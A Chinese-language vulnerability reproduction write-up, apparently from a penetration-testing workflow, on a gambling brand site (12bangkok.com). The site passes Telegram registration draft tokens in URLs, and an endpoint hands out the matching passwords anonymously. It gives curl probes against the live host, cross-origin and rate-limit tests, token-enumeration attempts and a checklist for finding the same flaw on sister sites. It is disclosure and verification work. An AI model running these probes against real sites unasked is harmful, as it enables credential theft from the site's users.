# MemberSite 系品牌站 Telegram 注册草稿凭据（draftToken / 明文口令）经 URL query 传递

> 来源实例：https://www.12bangkok.com（task#241 / finding_id=3410，verdict=verified）
> 性质：结构性缺陷（info-expose，medium）。零凭据即可证明「免门 + CORS * + 无频控 + 无引用来源策略」，
> 但**命中真实口令需要一枚由 Telegram bot 深链下发的真实 draftToken**，本条只以占位 token 复现结构。

## 1. 适用面与前置

- 目标族：MemberSite 品牌站 —— Next.js App Router 前端（`/_next/static/chunks/*.js`）+ 后端 `/api/OAuth/*` 控制器；
  错误体风格 `{"data":...,"traceId":...,"errorCodePrefix":"me","errorCode":0,"message":"","rawMessage":"","args":null}`；
  部分 action 落在 PerimeterX 挑战门内（`errorCode:114 / "Challenge Default Error"`）。
- 入口：
  - 深链页 `GET /<lang>/tg-join?draftToken=<token>`
  - 取件 `POST /api/OAuth/GetTelegramRegistrationDraft`（body `{"siteId":<n>,"draftToken":"<token>"}`）
  - 同控制器对照 `POST /api/OAuth/GetTicket`、`POST /api/OAuth/GetTelegramValidUrl`
- 凭据：**零账号、零 Cookie、零 Authorization**；`x-site-id` 头可整字段省略；`siteId` 字段亦可省略。
- 前置：需一个合法 `draftToken`（由 Telegram bot 深链下发）。**不要编造真实 token**，取证用占位串即可。
- 通道：必须直连（`curl --noproxy '*'` / 裸 TCP）。本目标平台 mitm 录制代理整体不可用，且中途会被改写产生假阴性。
- 限速：本目标实测无频控（15 连发无 429），但仍建议 ≥2s，避免把他站打挂。

## 2. 复现步骤

### 步骤 0 · 页面与响应头（先判"这类站有没有这个毛病"）

```bash
H='https://<brand-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

curl -sk --noproxy '*' -A "$UA" -D tgjoin.hdr -o tgjoin.html \
  "$H/th/tg-join?draftToken=test123&cb=r1"

# 三项安全头应全部缺失
grep -i -E 'referrer-policy|content-security|x-frame' tgjoin.hdr
wc -c tgjoin.html

# 第三方资源族计数（决定"外带面"有多大）
grep -oE 'https?://[a-z0-9.-]+' tgjoin.html | sort | uniq -c | sort -rn | head -20
```

实测（本目标）：

| 项 | 值 |
|---|---|
| 状态/类型/体积 | `HTTP/2 200` / `text/html` / `694571` B（建议关掉压缩或按解压后字节比对） |
| Referrer-Policy | 无 |
| Content-Security-Policy | 无 |
| X-Frame-Options | 无 |
| 第三方域计数 | `banner.picasso12.com`×35、`sportsimgs.picasso12.com`×15、`fonts.googleapis.com`×3、`www.googletagmanager.com`×2、`payment.picasso12.com`×2、`img.picasso12.com`×2 |
| 其他头 | `server: PWS/8.3.1.0.8`、`x-px`、`via`、`cache-control: private,no-cache,no-store,must-revalidate` |

另有 `set-cookie: 12bet_deviceType=1; Path=/; Domain=.<主域>; Secure; SameSite=lax`。

**判读要点（别过度定级）**：现代浏览器默认 `strict-origin-when-cross-origin`，HTTPS→HTTPS 跨域只发送 origin，
因此「完整 URL 含 draftToken 外带」需要额外条件才成立：深链被同源子资源/同源页面引用、URL 被聊天预览抓取、
被站内跳转/统计脚本以 `document.referrer` 或显式 `referrer` 参数采集、或客户端设置了 `referrer: unsafe-url`。
所以本条按「**缺失策略 + 大量第三方资源 = 风险成立**」定 **medium**，不按已直接观测的外带定 critical。

### 步骤 1 · 取件端点匿名可达（主判据）

```bash
curl -sk --noproxy '*' -D - -X POST "$H/api/OAuth/GetTelegramRegistrationDraft?cb=r2" \
  -H 'Content-Type: application/json' \
  -d '{"siteId":101,"draftToken":"x"}'
```

实测回显（185~183B 量级）：

```json
{"data":{"userName":null,"password":null},"traceId":"...","errorCodePrefix":"me",
 "errorCode":0,"message":"","rawMessage":"","args":null}
```

三条对照，缺一不可：

1. **去认证头**：不带 Cookie / Authorization / `x-site-id` → 仍 200/183B，无 `x-auth-error` 头。
2. **去 siteId**：body 只留 `{"draftToken":"x"}` → 仍 200/183B（siteId 非强制）。
3. **类型错证明字段真实存在**：`"draftToken":123` → 200 / 269B / `errorCode:9000`。
   没有这一步，你无法区分「字段真的被绑定」与「路由兜底返回空对象」。

> ⚠️ 命中与未命中的响应**完全同形**（183B、`userName:null,password:null`、`errorCode:0`）。
> 这就是为什么本漏洞不能用「null/null」当阴性判据。

### 步骤 2 · 同控制器鉴权粒度对照（证明是 action 级断裂，不是全局放开）

```bash
curl -sk --noproxy '*' -D - -X POST "$H/api/OAuth/GetTicket?cb=r3" \
  -H 'Content-Type: application/json' -d '{}'
```

实测：`HTTP/2 401` / 196B / `{"errorCode":114,"message":"Challenge Default Error"}`

**判读**：同一个 OAuth 控制器里，`GetTelegramRegistrationDraft` 完全不进 PerimeterX 挑战门，
`GetTicket` 有门 —— 说明是**按 action 挂门时漏挂**，而不是站点整体关闭了风控。
这条对照决定了报告该写成「鉴权粒度断裂」而不是「站点无防护」。

### 步骤 3 · CORS 与频控

```bash
# 跨域读取
curl -sk --noproxy '*' -D - -X POST "$H/api/OAuth/GetTelegramRegistrationDraft" \
  -H 'Content-Type: application/json' -H 'Origin: https://evil.example.com' \
  -d '{"siteId":101,"draftToken":"x"}'
# 预检
curl -sk --noproxy '*' -D - -X OPTIONS "$H/api/OAuth/GetTelegramRegistrationDraft" \
  -H 'Origin: https://evil.example.com' -H 'Access-Control-Request-Method: POST' \
  -H 'Access-Control-Request-Headers: content-type'
```

实测：200 + `access-control-allow-origin: *`；OPTIONS 预检 204。
同批 4 个端点（GetTelegramRegistrationDraft 200 / GetTelegramValidUrl 200 / GetTicket 401 /
AccountStrict/GetCustProfile 401）全部回 `ACAO:*` —— 是本站全局策略，不是单点。
同一 `draftToken` 无间隔 15 连发：`200 ×14 + 1 次 000`（网络抖动），**无 429、无锁定**。

### 步骤 4 · 控制器字段有效性交叉印证（排除"挂错路径"）

```bash
curl -sk --noproxy '*' -X POST "$H/api/OAuth/GetTelegramValidUrl" \
  -H 'Content-Type: application/json' -d '{"siteId":101,"deviceType":1}'
```

实测：200 / 197B `{"data":{"telegramValidUrl":"https://<落地域>"},"errorCode":0}`
`deviceType:0|2` → `https://m.<落地域>`（195B）；`deviceType:"x"` → 200/269B `errorCode:9000`。
同一控制器既有正常业务回显、又有类型校验分叉 ⇒ 步骤 1 的 183B 不是路由兜底假象。
（顺带产出运营方资产线索：Telegram 落地域名与主站不同域。）

### 步骤 5 · 前端 bundle 取证（把"口令回填"钉死）

```bash
curl -sk --noproxy '*' -A "$UA" "$H/" -o home.html
grep -oE '/_next/static/chunks/[^"]+\.js' home.html | sort -u > chunks.txt
# 逐个下载后 grep
grep -l 'GetTelegramRegistrationDraft' *.js
grep -o 'tg-join' *.js
```

实测片段（`_app-*.js`）：

```js
getTelegramRegistrationDraft:G.query({query:G=>{let{siteId:U,draftToken:K}=G;
  return{url:"OAuth/GetTelegramRegistrationDraft",method:"POST",data:{siteId:U,draftToken:K}}}})

useTgJoinPassword: let{data:K}=await G({siteId:Number(NEXT_PUBLIC_SITE_ID),draftToken:U},!0).unwrap();
  return K?.password?{status:"draft",password:K.password}:{status:"expired"}
```

页面 chunk：

```js
E=V.pathname.includes("tg-join"), W=E&&!!A.draftToken;
E&&at(A.draftToken).then(... eL("password", e.password ...))
```

**判读**：`draftToken` 明确来自 `pathname` 的 query 参数，取回的 `password` 被直接写入注册表单的
`password` 字段 —— 该口令就是注册后的账号口令。

## 3. 影响与定级依据

- 草稿口令（注册后即为账号口令）与其取件凭据 `draftToken` **同处一条 URL**；
- 该页面**无 Referrer-Policy / CSP / X-Frame-Options**，且加载数十处第三方资源；
- 取件端点**匿名可达、CORS `*`、无频控**，任何拿到 token 的一方都能直接换出 `userName + password`；
- 一旦深链被转发、被聊天/社交预览抓取、或页面从站内跳转并把 URL 带进第三方统计，凭据即外泄。
- **定 medium 而非 critical**：Referer 实际外带未在真实浏览器抓包复现（属推断）；
  且未取得任何真实 `draftToken` 命中样本，无真实口令泄露证据。

## 4. 已证否的路线（别重复走，很费时间）

| 路线 | 结论 |
|---|---|
| IDOR：按 `telegramId` / `chatId` 取回他人草稿 | **不成立**。真实绑定字段只有 `siteId + draftToken`（前端 bundle 明文 + `draftToken:123` → 9000 类型错双重证明） |
| draftToken 枚举 | **不成立**。64 个候选值（`1..40`、`101`、`1001`、`9999`、`123456789`、`1e9`、`5e9`、UUID、32 位 hex、base64、注入探针）全部恒回 183B `null/null`；命中与未命中**长度/字段/状态码完全一致**，无存在性 oracle |
| 写入面：`{"userName":"x"}` / `{"password":"x"}` 回填 | **不成立**，回填不被接受 |

## 5. 常见假阴性

1. **走代理**：平台 mitm/录制代理对本目标不可用；中途改写会让 200 变 401/000。一律 `--noproxy '*'`。
2. **打错前缀**：OAuth 在 `/api/OAuth/*`；主站 Next.js 侧另有 `/api/*` 路由族，容易 404 误判。
3. **只看 null/low 就下结论**：本接口未命中与不存在完全同形，必须靠 9000 类型错、或前端 bundle 反证字段真实。
4. **draftToken 过期/已消费**：`useTgJoinPassword` 有 `status:"expired"` 分支，前端可能只显示过期，不代表接口挂了。
5. **CDN 缓存干扰**：响应带 `x-response-cache` / `x-bdcdn-cache-status`，批量测试时给每个请求加唯一 `cb=` 参数。

## 6. 可复用判据一句话

> 站里有「深链落地页 + 凭据走 URL query」的组合时，三查即可定性：
> ① `grep -i 'referrer-policy'` 缺失 ② 页面第三方资源族 ≥ 数个 ③ 取件接口零凭据 200 且与同控制器其他 action 的 114/401 形成对照。
> 三者齐备 → 记 info-expose medium；再拿到真实 token 命中 `userName+password` → 升 high。